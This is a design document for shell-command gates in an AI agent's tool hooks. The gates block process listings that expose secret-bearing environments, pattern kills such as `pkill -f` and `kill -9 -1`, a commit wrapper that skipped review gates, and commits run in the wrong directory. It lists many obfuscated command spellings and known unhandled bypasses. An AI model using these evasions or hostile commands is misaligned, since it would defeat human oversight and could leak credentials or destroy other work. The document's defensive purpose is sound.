- **Known deliberate-attacker gaps, documented rather than chased** because each would need
  executing or parsing arbitrary shell: a runtime-built env var name, `source`-ing a file that sets
  a relevant variable, `CLOUDSDK_CONFIG` pointing at another configuration directory, a direct write
  of `log_http` into a configuration file, piped or process-substituted text, `ssh`, an
  interpreter's own subprocess call, a shell function wrapping gcloud, a program path held in a
  variable, and a quoted-delimiter heredoc fed to `cat` whose output is then fed to `bash -c`
  through command substitution. `knowledge/gcloud_identity_is_machine_wide.md` carries the full gap
  list.

**Detection strategy:** unlike gate 1 (which tokenizes real git subcommand argv via the shared
`_lib.git_segments()` git-specific tokenizer), gcloud has no shared tokenizer in this codebase.
This gate reuses `_lib`'s generic, git-agnostic segment splitter (`_lib._split_segments`) plus a
plain `shlex.split` per segment for the subcommand-argv checks, and — mirroring gate 1b's own
raw-text approach for a shell redirect that is not a git/gcloud invocation at all — scans the raw
command text directly for the ADC-file-write shapes.

**Parse-ambiguity fails closed**, the same posture as gate 1's `untokenizable-segment-with-git`: a
segment that mentions `gcloud` but cannot be tokenized unambiguously is a block candidate
(`untokenizable-segment-with-gcloud`), never silently allowed. `bash_gate.sh`'s bash fast-path
(the layer *before* this dispatcher — see "Architecture" above) was extended in the same change to
add `*gcloud*` to its case pattern; without that, a Bash command mentioning only `gcloud` (no `git`
token) would never even reach `pretooluse_bash.py` and this gate could never fire.

**Escape hatch:** reuses gate 1's exact `CSA_ALLOW_GIT_STATE_OPS` var and inline-tripwire
convention rather than minting a new name — this is the same class of "operator-only machine-state
mutation, meant to be set for exactly one command" override.

### Gate 1d — `block_process_env_listing`: process listings that print a secret-bearing environment (OtherApp #nnnn) and pattern kills (OtherApp #nnnn)

**File:** `hooks/block_process_env_listing.py`. **Pure core:** `decision(command) -> (block, reason)`;
the dispatcher wraps it in `_process_env_listing_block()` right after gate 1c, with `git_state=False`
(no escape hatch). The import is guarded: a module that fails to import disarms only this gate, never
the dispatcher.

**Why:** every with-secret wrapper (`scripts/with-gsm-secret.sh` and its kin) hands the secret to its
child in an environment variable. On macOS `pgrep -fl <pattern>` prints a match's environment strings
after its argv, so on 2026-10-22 one liveness check copied a staging test password into a transcript.

**Denies** (at command position, after `ENV=` prefixes and `sudo`/`env`-style wrappers, and inside
`bash -c`, `eval`, `$( )` and `watch` bodies, to depth 3): `pgrep` with both `-l`/`--list-name` and
`-f`/`--full`, or `-a`/`--list-full` (`pgrep-full-listing`; on macOS `-a` means "include ancestors",
a harmless false positive); `ps` with `-E` or a dashless BSD option word containing `e` or `E`
(`ps-environment`: macOS reads `ps auxE` as flags and `E` prints the environment, and `-M` takes no
value there, so `ps -ME` is denied too); any token ending in `/proc/.../environ`, including after an
attached `<` and under `/task/<tid>/` (`proc-environ-read`). Command names compare case-insensitively
(a case-insensitive volume runs `PS` as `ps`), and `pgrep`/`ps` after any pass-through launcher
(`caffeinate`, `script -q /dev/null`, `stdbuf`, `setsid`, `taskset`, `chrt`, `unbuffer`, `ionice`) is still judged:
the gate keeps no wrapper list of its own any more, it reads them through the shared `_lib.unwrap_command` (#nnnn
part c; the old `_EXTRA_WRAPPERS` scan of the whole argv is deleted).
An untokenizable segment that matches those shapes as raw text fails closed
(`untokenizable-process-listing`), as does an internal error on a matching command
(`gate-internal-error:<Type>`).

**Allows** `pgrep -f <pattern>` (PIDs only), `pgrep -l <name>` (names only), `ps -e`, `ps -A`,
`ps aux` and `ps -o ... -p <pid>` (value flags such as `-o` consume their value, so `ps -o etime` is
not read as flag `e`). Quoted prose such as a commit message or issue body that mentions `pgrep -fl` is
not a command word and is allowed. The deny message names these safe forms. A full command line
(`ps aux`, `ps -o command`) is out of scope: secrets travel in the environment, never argv. Not handled:
`cd /proc/1 && cat environ` (Linux only). Linux-only value flags are not modelled (they would
reopen `ps -CE` on macOS), so `ps -C node` and `ps -eo pid,etime --sort etime` deny on the safe side;
use `pgrep -f` or `ps -o pid= -p <pid>` instead.

**Process kills (OtherApp #nnnn).** The fleet rule is "kill only PIDs you started, never by pattern or by name".
2026-10-25 a lane agent ran `pkill -f "no:cacheprovider"` and killed every pytest on the machine. Same segment
walk, same `_lib.unwrap_command`, same `bash -c` / `eval` / `xargs` bodies, same modes, no escape hatch. The gate
reads the shapes below; "Not handled" lists the shapes known to get through (each a strict xfail row), and the fleet
rule binds all of them. **Denies**:
`pattern-kill` (a `pkill`, `killall` or `killall5` by a path, a backslash or quote split or in any case; behind
`sudo`/`env`/`nohup`/`timeout` or a launcher the gate lists (`doas`, `busybox`, `parallel`, `chronic`, `flock`, ...);
inside `bash -c`/`eval`/`xargs`; as the command a `find -exec/-execdir/-ok/-okdir` (`;` or `+`) or `fd -x` runs; as the
script a shell reads from a here-string, a heredoc or an `echo`/`printf`/`cat` upstream of it, whatever option cluster the
shell wears (`bash -euo pipefail <<< 'pkill x'`, `zsh -eo pipefail`, `sh -eu -o pipefail /dev/stdin`, `bash -so pipefail`,
`bash -`: a cluster with `s` reads stdin, a cluster with `o`/`O` takes the next word as its option argument, `-`,
`/dev/stdin`, `/dev/fd/0` and `/proc/self/fd/0` are stdin). The gate reads the argv the shell actually receives: every
redirection and its operand (`2>/dev/null`, `2>&1`, `&>f`, `>&2`, `>>f`, `>|f`, `<<<`, `<<`) is taken out before the option scan, so
a redirection never fills an option's argument slot (`bash -euo 2>/dev/null pipefail <<< 'pkill x'`, `bash -o 2>&1 pipefail <<<
...`, and a dangling `bash -euo <<< 'pkill x'` or `bash -O <<< ...` read stdin and are denied); a `>|` is not cut as a pipe; as a program word the shell builds: `$(which pkill) -f x`,
`"$(which pkill)" -f x`, `P=$(which pkill); $P`, `${x}pkill`, `p$(:)kill`, `pk$x''ill`, `${K:-pkill}`, `${HOME:+pk}ill`,
`${HOME/*/pk}ill`, a default or alternate that holds another expansion (`${K:-pk${J}}ill`, `${K:-${J:-pk}}ill`,
`${HOME:+${HOME:+pk}}ill`; nested up to nine levels), `K=pkill; $K -f x`, and a killer variable used inside a nested body (`K=pkill; eval "$K -f x"`,
`K=pkill; bash -c "$K -f x"`, `P=$(which pkill); eval "$P -f x"`); a built `kill` fed by a search (`k$(:)ill -9 $(pidof x)`,
`xargs k$(:)ill`); `pkill -P` too);
`kill-from-search-substitution` (`kill $(pgrep -f x)`, `` kill `pidof x` ``, `kill -9 "$(lsof -t -i :80)"`);
`kill-from-search-pipeline` (`pgrep -f x | xargs kill`, also `|&`, `<(...)` or a here-string); `kill-minus-one`
(`kill -9 -1`, `kill -s KILL -1`, `kill -- -1`, a lone `kill -1`; the spellings bash accepts as -1: `kill -9 ' -1'`,
`kill -9 $"-1"`, `kill ${PID:--1}`, `kill -9 -1$x`; an arithmetic operand is possibly -1 and denied: `kill -9 $((-1))`,
`kill -9 -$((1))`, `kill -9 $[-1]`, `kill $((pid))`; a minus, an expansion and a 1: `kill -9 -${x}1`; `kill -1 1234` is SIGHUP to 1234 and is allowed);
`untokenizable-pattern-kill` (a segment the gate cannot tokenize is checked only by the raw-text fallback (a `pkill`/`killall` head, or `kill` followed by a `$(`/backtick substitution); it is not a general fail-closed). The shared tokenizer glues an unspaced redirection operator to its word (`pkill>/dev/null -f x`, `bash<<<'pkill x'`) and reads an apostrophe in a `#` comment or an unquoted heredoc body as an open quote, so `decision` also reads the command without its comments and with every redirection operator spaced out (deny-only; `<(` and `>(` are left alone), and knows zsh's `>!` `>>!` `>&|` `>&!` `&>!`, a named fd (`{fd}>f`) and `zsh --emulate <value>`). **Allows** `kill <pid>`, `kill $pid`, `kill "$!"`, `kill %1`, `kill -- -<pgid>` (the replacement for
`pkill -P`), `kill -0 <pid>`, `kill -l` (also `kill -l $((x))`), `kill -${S:-1} 1234`, `kill $(cat <pidfile>)`, `pgrep -f x`
with no kill, `ps` listings, `find . -exec grep kill {} \;`, `bash <<< 'echo pkill is banned'`, a shell that runs a script file
(`bash run.sh <<< 'pkill'`, `bash -euo pipefail run.sh <<< x`, `bash -euo pipefail run.sh 2>&1`,
`bash -o 2>/dev/null pipefail run.sh <<< x`: the script file is the operand once the redirections are out) and quoted prose that mentions pkill. **Known
over-denies** (each a deny, never an allow): `kill -0 -1`, `kill -l $(pgrep x)`, `echo 'unterminated pkill`, a launcher
whose arguments merely name pkill (`chronic echo pkill`), `ls $(pwd)/pkill`, `kill $((pid))` and `kill -$((sig)) 1234`
(the gate does not evaluate arithmetic), `kill -9 $-1`, `bash - run.sh <<< x`, `bash <<EOF run.sh` (a heredoc before the operand ends the scan), `K=pkill; bash -c '$K -f x'`, prose with an apostrophe beside the word pkill in a comment or an unquoted heredoc body (`echo hi # don't pkill`; quote the delimiter, `<<'EOF'`). The deny
message names the safe forms.
**Not handled** (pinned as strict xfail rows in `tests/test_block_process_env_listing.py`): an interpreter that kills
for itself (`python3 -c "os.system('pkill x')"`, `os.kill(-1, 9)`); a launcher the gate does not list
(`cpulimit -l 50 pkill x`, `ssh localhost pkill x`); a word built by a glob (`/usr/bin/pk?ll`), a brace list (`p{k,}ill`) or a command's output (`$(echo pk)ill`); a default or alternate nested ten or more levels deep (the gate reads nine); a script a shell reads through a process substitution (`bash <(echo 'pkill -f x')`, `source <(echo 'pkill -f x')`: the producer is judged as an ordinary command and `echo` of a quoted string is prose; the shim still dispatches on the literal `pkill`, so this is a gate miss, not a shim miss); an ANSI-C hex escape beside an expansion in one word (`pk$x$'\x69'll`); a pid that is -1 only after the shell computes it (`X=-1; kill -9 $X`, `kill -9 $(echo -1)`, `kill -9 "$(echo -1)"`); `kill $(<pidfile)`; a script a shell reads from a file or from a producer other than echo/printf/cat; a program
word built from a variable the command does not set as a plain `NAME=value` (`K=pk; ${K}ill x`, `read K <<< pkill;
$K x`) or by `kill` itself (`K=kill; $K -9 -1`); pids held in a variable or loop filled from pgrep
(`pids=$(pgrep x); kill $pids`, `for p in $(pgrep x); do kill $p; done`); a pidfile somebody else wrote; `kill 0`;
`fuser -k`; `kill $(fuser 80/tcp)`; `skill`. Shim-only misses: the shim reads a built word through four levels of nested substitution only, so a
word built five deep (`p$(a $(b $(c $(d $(e)))))kill x`) and a default or alternate nested five deep (`${a:-${b:-${c:-${d:-${e:-pk}}}}}ill x`) are fast-allowed and never reach the
gate, which would deny them (each pinned as a "KNOWN MISS" allow row in `tests/test_bash_gate_patterns.sh`); it hands every ANSI-C quote that holds a
backslash escape to python, so each `$'\n'` costs one spawn. A heredoc whose delimiter the gate cannot parse is not a
residual: its body is walked as commands. Pre-existing and not fixed here (GH #nnnn): the gate is super-linear on a
crafted input (`kill "$(a) "` repeated to 40 KB took 3.9 s; 13 nested `chronic` plus 16 KB of arguments 11 s); the fix is a
size or time budget in `decision()` that fails closed.

**Not enforcing:** like gates 1 and 1c (#nnnn), a 1d block in a non-enforcing repo writes the
would-block row AND asks (denies in a subagent), so the listing never runs unseen.

**Fast path:** `bash_gate.sh` dispatches on `pgrep` in any case (and the quote-split `p'g'rep`),
`*/environ*`, and `ps` in any case at a command start (after a space, quote, separator, `(`, backtick,
`/`, newline or tab) followed by a space, tab, quote or backslash. Residual: a deliberately obfuscated spelling
(`p"g"rep`, `pg\rep`, `'p's`) fast-allows; this is an accidental-use gate, and such spellings have no end. Pinned by the
"gate 1d" rows of `hooks/tests/test_bash_gate_patterns.sh`; the decision table and dispatcher wiring
are pinned by `hooks/tests/test_block_process_env_listing.py`. `bash_gate.sh` also dispatches on `pkill` and `killall` in
any case with quote or backslash splits between the letters, on `kill` together with `pidof`, `lsof`, `xargs`, `-1`,
`-00`/`-01`, `$((` or `$[`, and on a program word built from `${...}`, `$(...)`, backticks or `$name` that reads as one of
those once the expansions are removed (`p$(:)kill`, `pk${x}ill`, `${HOME:+pk}ill`, `${K:-pk${J}}ill`; four levels of nesting), and on a `-1` that appears only once the expansions are removed (`kill -9 -${x}1`). It runs in the
main `case`'s `*)` branch, so a payload another arm already dispatches never pays for it, and it is linear in the payload:
up to three forks, each over the whole payload, and only when the payload needs them. (1) A pre-pass `sed`, only when the
payload holds an ANSI-C quote `$'..'`, a locale quote `$"..` or a backslash-newline: it rewrites an ANSI-C quote that holds
a backslash escape to the literal `pkill` (so the gate decodes it; each such quote costs one python spawn), turns a plain
ANSI-C or locale quote into an ordinary one and joins a line continuation. (2) One `tr` fork strips quotes and backslashes,
skipped when the pre-pass copy holds none, and reused from the BUILT-WORD arm's own copy when the payload is untouched
(a flag local to the shim, never an environment variable). (3) One `sed` fork strips expansions (defaults, alternates and
pattern-substitution replacements kept; that rule runs four times inside the same `sed`, so a default that holds another expansion is
read four levels deep), only when the payload holds a `$` or a backtick. Then single-run `case`
globs; the companion words are checked in the expansion-bearing copy and again in the stripped copy, both strings the shim already holds, so
the fork count stays three. A multi-star glob or `${payload//x/}` is quadratic under macOS /bin/bash 3.2 (r1 took 21 s on an 80 KB payload);
`tests/test_bash_gate_patterns.sh` pins 200 KB payloads under 1 s. A bare `*kill*` was rejected because "kill" is a
substring of "skill"/"skills"/"killed" and this repo has `.claude/skills/`. `pgrep` and `ps` reach python through the
existing arms. Over-match, one python spawn then allow: prose that says pkill, `kill -1 1234`, `kill 1234; echo $((1))`, and
the whole-payload `-1` test, which also fires on a `-1` inside a session or tool-use id when the payload says `kill`.

### Gate 2 — `block_unscoped_commit`: the add/commit subset, with its own message

**File:** `hooks/block_unscoped_commit.py`. **Pure core:** `decide(event) -> Decision`.

Functionally a subset of gate 1's `add`/`commit` checks (bulk `add`, `commit -a`), kept as its
own module purely so the operator sees a distinct, more actionable message ("stage explicit
paths... commit with: `git commit -m "..." -- <path>`...") rather than gate 1's generic
git-state-mutation text (module docstring of `block_unscoped_commit.py`). Also honors the same escape hatch and
inline tripwire as gate 1.

### Gate 2b — `block_commit_wrapper`: the safe_commit.py wrapper is not a commit path (GH OtherApp #nnnn)

**Lives inside `pretooluse_bash.py` itself** (no separate module) — `_commit_wrapper_block()` and
`_invokes_commit_wrapper()` in `pretooluse_bash.py`. Sits in gate 2's slot: after gates 1 to 2 and before
gate 3. Added 2026-10-22 (OtherApp #nnnn, probe P4).

**The bypass it closes:** a commit made through `python3 scripts/safe_commit.py` skipped gates 3, 3b, 3c
and 4 and left no enforcement-log row. The wrapper spawns `git` itself, so the command the hook sees never
holds a `git` token: `bash_gate.sh`'s substring arms did not match, and the dispatcher's tokenizer saw
`python3`, not `git`. The two problems the wrapper was written for are already covered elsewhere (the
per-worktree commit mutex is gate 4; the pre-commit stash leak is closed by the Product snapshot launcher,
`scripts/hooks/precommit_snapshot.sh`), so the fix is to deny the wrapper as a commit path rather than to
rebuild the gates inside it.

**What it matches:** a segment that RUNS the script, in any of these shapes — a Python interpreter token
(`python`, `python3`, `python3.x`, `py`) followed by optional interpreter flags and then a path ending in
`/safe_commit.py` (or the bare `safe_commit.py`), or `-m <pkg.>safe_commit`; the script executed directly
(it carries a shebang and the exec bit); behind an `ENV=` prefix, `cd X &&` (and the other segment
separators), any pass-through wrapper `_lib.unwrap_command()` reads (`sudo`/`env`/`command`/`exec -a`/`time`/
`nohup`/`nice`/`timeout`/`stdbuf`/`ionice`, and since #nnnn part c `caffeinate`/`script`/`setsid`/`unbuffer`/`taskset`/`chrt`, with their option values; #nnnn; and the NAME of `coproc NAME { ...; }`,
#nnnn), `bash -c "..."` / `bash -lc` / `bash -co pipefail "..."`, `eval` (`eval -- ...` too), `xargs`
(`echo x | xargs python3 scripts/safe_commit.py`), a here-string (`bash <<< '...'`) or a shell heredoc body; the
nested body is read through `_lib.nested_command()` united with this gate's own here-string and heredoc
readers (#nnnn). A body more than four levels deep is not read segment by segment: it **fails closed** on
its raw text, a Python interpreter naming the wrapper or the script at a command position, so depth cannot
hide the wrapper. An untokenizable segment gets the same test on its raw text. Three finer points of the interpreter step: a bare `--` ends option parsing, so
`python3 -- scripts/safe_commit.py` is a run (the operand after `--` is the script); a long option that
takes a value (`--check-hash-based-pycs <mode>`) does not leave its value standing as the script operand;
and the names match **case-insensitively** (`Safe_Commit.py`, `PYTHON3`, `BASH -c`), because this
machine's volume is case-insensitive and the differently-cased file name opens the same file — the one
exception is the `-m <module>` form, which stays case-sensitive because Python's import system checks
case (`-m Safe_Commit` is an `ImportError`, not the wrapper). An unclosed heredoc fed to a shell (or more
heredoc openers than the extractor will scan) is **ambiguous** and denied, since the executed body cannot
be read to its end.

**What it does not match:** reading or testing the file — `cat scripts/safe_commit.py`, `grep safe_commit
scripts/*.py`, `python3 -m pytest scripts/tests/test_safe_commit.py`, `python3 -c ...` with the file as a
stray argument — and an ordinary commit that edits the wrapper (`git commit -F <msgfile> --
scripts/safe_commit.py`). Known gaps, out of reach for a static reading of the command (like every
sibling gate's dynamic cases): a pipe into a shell (`echo '...' | bash`; only the heredoc form
`cat <<'EOF' | bash` is read), a quote-split name (`safe_comm''it.py` — the substring prefilter never
sees the joined name), a dynamically built name (`safe_$(...)`), and launchers this gate does not
unwrap (`uv run`). Reading the file through the same launchers (`eval -- cat scripts/safe_commit.py`,
`xargs cat scripts/safe_commit.py`, `coproc N { cat scripts/safe_commit.py; }`) is still free, and so is
`coproc N python3 scripts/safe_commit.py`, where bash reads N as the program and the rest as its arguments.

**Deny:** logs and denies under its own hook label `block_commit_wrapper`, reason `commit-wrapper-bypass`.
The message says that the wrapper skips the pathspec-scope, pre-commit-review, dirty-config and claim gates
(3, 3b, 3c, 4), and names the one sanctioned shape: record the review with `python3
~/.claude/hooks/record_review.py --pre-commit --clean --paths <paths>` as its own call, then `git commit -F
<msgfile outside the repo> -- <paths>`.

**Posture:** the usual `enforcing()` switch (not enforcing: a `would-block` row, the command runs). No
escape hatch (`git_state=False`) and no per-gate rollback lever — gate 3c has one
(`CSA_NO_DIRTY_CONFIG_GATE`), this gate deliberately has none; `CSA_DISABLE_HOOKS=1` is the only way off.

**Fails closed on its own error**, like gates 1 and 2 and unlike the gates after it:
`_commit_wrapper_block()` catches an exception from `_invokes_commit_wrapper()` and denies it as
`gate-internal-error:<ExceptionType>`, the same reason family gates 1 and 2 use (so `_is_gate_fault()`
recognizes it and the agent sees the guard-fault remediation, which for this gate names only the kill
switch because there is no escape marker to offer). Without that catch the exception would reach
`resolve_block()`'s blanket `try/except`, which allows the command and skips gates 3 to 6 for every
command that mentions `safe_commit`, an ordinary `git commit -- scripts/safe_commit.py` included.
The fault block is `git_state=False` like the verdict block, so the escape hatch does not rescue it.
An error raised anywhere outside this gate still falls to that blanket handler (GH #nnnn).

`bash_gate.sh` routes the wrapper to the dispatcher with a case-insensitive bracket-glob arm
(`*[Ss][Aa][Ff][Ee]_[Cc][Oo][Mm][Mm][Ii][Tt]*`, written as a glob so the other arms keep their exact
case; a bare substring, so a mere `cat` of the file also costs one Python spawn that then allows it);
`hooks/tests/test_bash_gate_patterns.sh` pins that arm and `TestGateCommitWrapper` in
`hooks/tests/test_pretooluse_bash.py` pins the matcher.

### Gate 2b's neighbour — `commit_cwd_resolver`: which directory does the commit run in? (#nnnn part a)

**Lives inside `pretooluse_bash.py`** (`_unresolvable_cwd_block()`, called from `resolve_block()` right after
`css.should_guard(ev)` and before gates 3, 3b and 4), with the walk itself in `_lib.resolve_git_cwd()`. It is
not counted as its own gate, like 2b. Gates 3, 3b and 4 each resolve a repo from one directory: if that is the
session cwd while the commit really runs somewhere else, they scope, review and claim the wrong tree, and a
non-repo directory makes all three ALLOW.

**What the walk reads.** `_lib.resolve_git_cwd(command, cwd)` returns `(directory, resolved)` and
`effective_git_cwd()` is its first element. It walks the command segment by segment, in order, and the directory of
the segment that CARRIES the commit decides:

- `cd X` and its zsh synonym `chdir X` (`pushd`, `popd`, `cd -`, `source FILE` / `. FILE` and `emulate ... -c BODY` move the shell
  somewhere the text does not name, so they fail closed), `env -C X` / `--chdir`, `sudo -D X` / `--chdir`, the commit's own global `git -C X` (several
  chain, a later relative one resolves against the earlier), and the body of `bash -c`, `$(...)`, a backtick
  pair, `( ... )`, `xargs` and the other nested readers (depth below 3, the same bound as `git_segments()`). A
  shell's `-c` body, `xargs` and the substitutions are **subshells**: a `cd` inside moves nothing outside. An
  **`eval` body is the exception: it runs in the current shell**, so the directory it ends in is the parent's
  (`eval 'cd /o' && git commit` and `eval cd /o && git commit` commit in /o; a piped `eval` is a subshell; an
  `eval` that enters a directory the text cannot name, that holds an unquoted or double-quoted `$` or backtick
  expansion (`eval $X`, `eval "$X /o"`: the body is built at run time), or that sits at the nesting bound with a
  `cd`, makes the later commit unresolved).
- A `cd` joined by `&&` to what follows runs the commit in the new directory (a failed `cd` stops the chain, so the
  commit never runs in the old one); `;`, a newline, `||` and `&` mean the `cd` may have failed, so the candidates are
  the cd target AND the old directory. A `cd` (or an `eval` that enters a directory) right after a `||` is
  **conditional**: it runs only when the left side failed, so once it is done the directories the left side ended in are
  candidates again and stay through every later `&&` (`true || cd /x && git commit` commits in /x or where the shell
  was, so it is unresolved; `true || cd /a && cd /b && git commit` is /b, the second `cd` runs on both paths; a subshell
  on the right of the `||` moves nothing). A **`cd` run through an external launcher** (`env cd /x`, `nice`, `nohup`,
  `sudo`, `timeout 5`, `caffeinate`, `stdbuf`, `ionice`, `exec`, `coproc`) is a separate program in a child process,
  so it moves nothing in the shell (`env cd / && pwd` prints the old directory); only `builtin`, `time` (a keyword) and
  plain `VAR=val` prefixes keep the builtin `cd` (`_lib.unwrap_command_launchers` names the wrappers). **`command cd`
  is shell-dependent:** zsh (the Bash tool's shell) runs the external `/usr/bin/cd` for `command cd /x`, so the shell
  does not move (`command cd /private/tmp && pwd` prints the old directory, verified live), while bash runs the builtin
  and does move. The walk keeps BOTH directories as candidates, exactly like the tail of a pipeline, so `command cd T
  && git commit` and `command eval 'cd T' && git commit` are unresolved and denied (#nnnn part a, round 7, B2: they
  used to resolve to T, so a commit that ran in the session repo was judged in T).
  An `eval` behind an external launcher runs nowhere in this shell either. A segment that is not the last of its
  pipeline, or that is followed by `&`, is a subshell in every shell, so a `cd` there changes nothing for the next
  segment. **The last command of a pipeline is shell-dependent:** bash runs it in a subshell, but zsh (the Bash tool's
  shell) runs it in the current shell, so `true | cd /o && git commit` commits in /o under zsh and in the old
  directory under bash. A `cd`, `pushd`, `popd` or `eval` there adds its target as a candidate beside the old
  directory, so the commit is unresolved and denied (a later `cd` that runs on both paths still decides it).
  **The per-segment rule is not the whole rule: a compound command is one element of a pipeline.** A brace group
  `{ ...; }`, an `if`/`while`/`until`/`for`/`select`/`case`/`repeat`/`foreach` body (also zsh's short forms `for i (1)
  { ...; }`) is a subshell when a `|` or an `&` follows its closer (`}`, `fi`, `done`, `esac`, `end`), however many
  segments sit inside it: `{ cd /o && true } | cat && git commit` commits in the OLD directory (zsh 5.9 prints the old
  directory for `{ cd ../x } | cat; pwd`), because the `|` is next to the closer and never reaches the `cd`. The walk
  keeps a group stack (`_lib._group_events`, `_Group`): it saves its state where a group opens and, at the closer,
  restores that state when a `|` or `&` follows (a redirection between the closer and the `|` does not matter), or
  takes the union with it when the group is the tail of a pipeline (`cat | { cd /o && true } && git commit` is
  unresolved). The anonymous function `() { ...; }` is a function definition, so one that holds a `cd` word makes the
  directory unknowable. A quoted or backslashed brace is not a closer. (#nnnn part a, review round 5: five shapes
  came back resolved to the cd's directory and an unreviewed commit in the session repo was allowed with no log row.) zsh's
  precommand modifiers `noglob`, `nocorrect`, `-` and `repeat N` run their command in this shell. They are read
  **once, in the shared unwrap (`_lib._unwrap`)**, so EVERY gate that reads a segment's real program sees through them,
  not only this walk: `noglob git stash` (gate 1), `repeat 2 git push origin main` and `- gh pr merge 5` (gate 7) and
  `nocorrect git commit` (gates 3 and 3b) are judged exactly like the bare command, in any order with the other
  wrappers (`command noglob git stash`, `noglob env -C /x git stash`). `noglob`, `nocorrect` and `-` are control words;
  `repeat` is a launcher that takes one count (`PASSTHROUGH_POSITIONALS`, named by `unwrap_command_launchers`), and
  because it runs its command N times a relative `cd` under it is unknowable. (#nnnn part a, round 3: before this
  the unwrap did not know them and each of those commands was allowed with no log row; the walk kept a private copy
  of the list, now deleted.) `(`, `$(` and backtick push the
  state and the closer pops it, so `(cd /o && git status); git commit` commits in the old directory.
- **A `[[ ... ]]` condition ends at its bare `]]`, and a cd-like word the walk did not read as the program is an unknown
  directory.** In zsh the bare `]]` that closes a `[[` ends the condition, so a body keyword, a brace or a bare command
  may follow it with no separator: `if [[ 1 ]] then cd /o; fi && git commit`, `if [[ 1 ]] { cd /o }; git commit`,
  `if [[ 1 ]] cd /o; git commit`, `while [[ 1 ]] do cd /o; break; done; git commit` (zsh 5.9 prints the target
  directory for each). The shared segmenter (`_lib._split_segments`, which every gate reads) used to keep the rest of
  the line as arguments of `[[`, so the walk read the program as `if`/`[[`, never saw the `cd`, and returned the
  session directory as resolved (gate 3b allowed an unreviewed commit in the target repo; gates 1, 2 and 7 never saw a
  state verb after the `]]` either). It now splits the segment after the bare `]]` that closes a `[[` opened in command
  position, when another word follows (a `]]` followed by an operator, a redirect or the end splits nothing extra; a
  `[[` that is an argument, quoted, or a glob class such as `[[:space:]]` is no condition). The count of open `[[` is not
  reset by `;` or `)`, so `[[ -z $(cd /q; pwd) ]] then cd /o` splits too. **Fail-closed fallback**
  (`_lib._hidden_shell_mover`): a segment that holds a bare `cd`, `chdir`, `pushd`, `popd`, `eval`, `source` or `.`
  word directly behind a word that leaves the next word in command position (`]]` after a `[[` program, `{`, `}`,
  `then`, `do`, `else`, `elif`, `!`), and that word is not the segment's program, makes the directory unknown, so the
  commit is unresolved and denied (this also covers `if true { cd /o }`, which has no `[[` at all). The fallback looks
  through `repeat N` (the count word is skipped, `repeat` is in `_MOVER_PREFIX_WORDS`), so `if (( 1 )) repeat 1 cd /o`
  is caught. It also treats every control keyword (`if`, `while`, `until`, `!`, `then`, ...) and a `{` as leaving the
  next word in command position, whether that keyword is the segment's program or a later word, and it counts the
  `[[` conditions it has opened, so a nested short form such as `if [[ 1 ]] if [[ 1 ]] cd /o` or a `{` program followed
  by `cd /o` is caught; a `]]` closes only a `[[` that stood in command position (`echo [[ x ]] cd` is an echo).
  The splitter's own command-position test (`_in_command_position`) skips the count word behind `repeat`, so the
  `{`, `[[` and `always` that follow `repeat 1 if [[ 1 ]] ...` still re-arm it (round 6, A). Since round 6 a `{`, a `}` and the `always` of a `{ } always { }` block are segment boundaries in the
  splitter (item 2 below), so the commands inside a brace or `always` block are segments of their own in command
  position and the per-segment logic reads them: `repeat 1 cd /o`, a short-form `if [[ 1 ]] cd /o` and `until [[ ... ]]
  cd /o` inside `always { }` are caught the same way as outside it. A word inside quotes
  or an argument is not behind such a word, so `git commit -m 'fix cd then source'`, `git add source .` and `echo
  [[ x ]] cd` still resolve. (#nnnn part a, review round 5: eight shapes came back resolved and five were allowed
  end to end with no log row.)
- **A mover is looked for in command position, whatever the shell strips in front of it** (#nnnn part a, round 7,
  B1). The round-5 fallback only saw a mover directly behind `]]`, `{`, `then`, ... and three other ways of putting a
  mover where the walk did not look were still open (each moves the zsh 5.9 shell, verified with `zsh -fc`, and each
  was allowed end to end with no log row while `cd T && git commit` was denied). They are closed in the shared reader,
  so every gate that unwraps sees them, not only this walk:
  1. **A redirection word in command position** (`2>/dev/null cd T`, `>f cd T`, `</dev/null cd T`, `2>&1 cd T`,
     `&>f cd T`, `> f cd T`, also between assignments and behind `then`, `{` and the like). The shell removes it, with
     its target, before it looks for the program. `_lib._strip_prefix` (called by `_unwrap` on every pass, so also
     behind `sudo` and `env`) now drops leading redirections as well as `NAME=value`, so the `cd` is the program and
     `2>/dev/null cd T && git commit` resolves to T. The `&` of a redirection (`2>&1`, `>&2`, `<&3`, `&>`, `&>>`,
     `>&-`) is part of its word in the shared splitter itself (item 5 below), so `2>&1 cd T` stays one
     segment and no per-caller fold is needed (round 8 deleted the `_cwd_items` fold). The hidden-mover
     fallback looks through redirections, assignments and the precommand modifiers (`noglob`, `command`, `builtin`,
     `time`, `exec`) before it decides whether a word is in command position, so `if true { 2>/dev/null cd T }`,
     `{ noglob cd T }` and `{ X=1 cd T }` are unresolved. A quoted or backslashed form (`'cd'`, `\cd`) counts as `cd`.
  2. **A brace glued to a word** (`{cd T} && ...`, `{eval 'cd T'}`, `{ cd T}`, `then {cd T}`). zsh reads a `{` in
     command position as the group opener even with a word glued to it and a `}` glued to the end of a word as its
     closer. `_lib._split_segments` splits the glued `{` from the word and the glued `}` from its word, tracking which
     braces are groups opened in command position and which are arguments (`${x}`, `{a,b}`, `find -exec ... {}`,
     `awk '{print}'`, quoted braces), which it leaves alone. An argument brace (`{a`, `a{`) is scoped to its word and
     forgotten at the next unquoted whitespace or operator; a `}` closes the innermost block only when it ends a word,
     and a standalone `}` word closes it whatever argument braces came before; a `}` in the middle of a word (`a}b`,
     `}x`) is an ordinary character; a `${` owns the next `}` (round 6, B: `{ echo {a } always { if [[ 1 ]] cd T }` and
     `{ true a}b } always { ... }` used to leave the second block out of command position). **Round 6, B2:** a block-opening `{` now ENDS its segment,
     a block-closing `}` starts a new one, and the `always` that joins two zsh blocks (`{ try } always { cleanup }`) is a
     segment of its own, so every command inside a `{ }` or `always { }` block is a segment in command position, as it
     already was in `{ a; b; }`. Before, `{ true } always { git stash }` was ONE segment led by `{`, so gates 1, 2 and 7
     never saw the git verb (`git_segments` returned `[]`) and `{ true } always { repeat 1 cd T }`,
     `{ true } always { if [[ 1 ]] cd T }` and `{ true } always { until [[ ... ]] cd T }` resolved to the session
     directory. Consequences, all intended: a glued group such as `{cd T} && git commit` now resolves to T instead of
     being unresolved (the `cd` is read as the plain `cd` it is), and `{git stash}` surfaces `git stash` with no
     trailing `}` word. Braces that open no block split nothing.
  3. **A trap body** (`trap 'cd T' DEBUG`, also `ZERR` and `ERR`; also `trap -- 'cd T' DEBUG`): the body runs in this
     shell before a later command, so it can move the shell, or change what a later `cd` means (`disable cd`). Round 7,
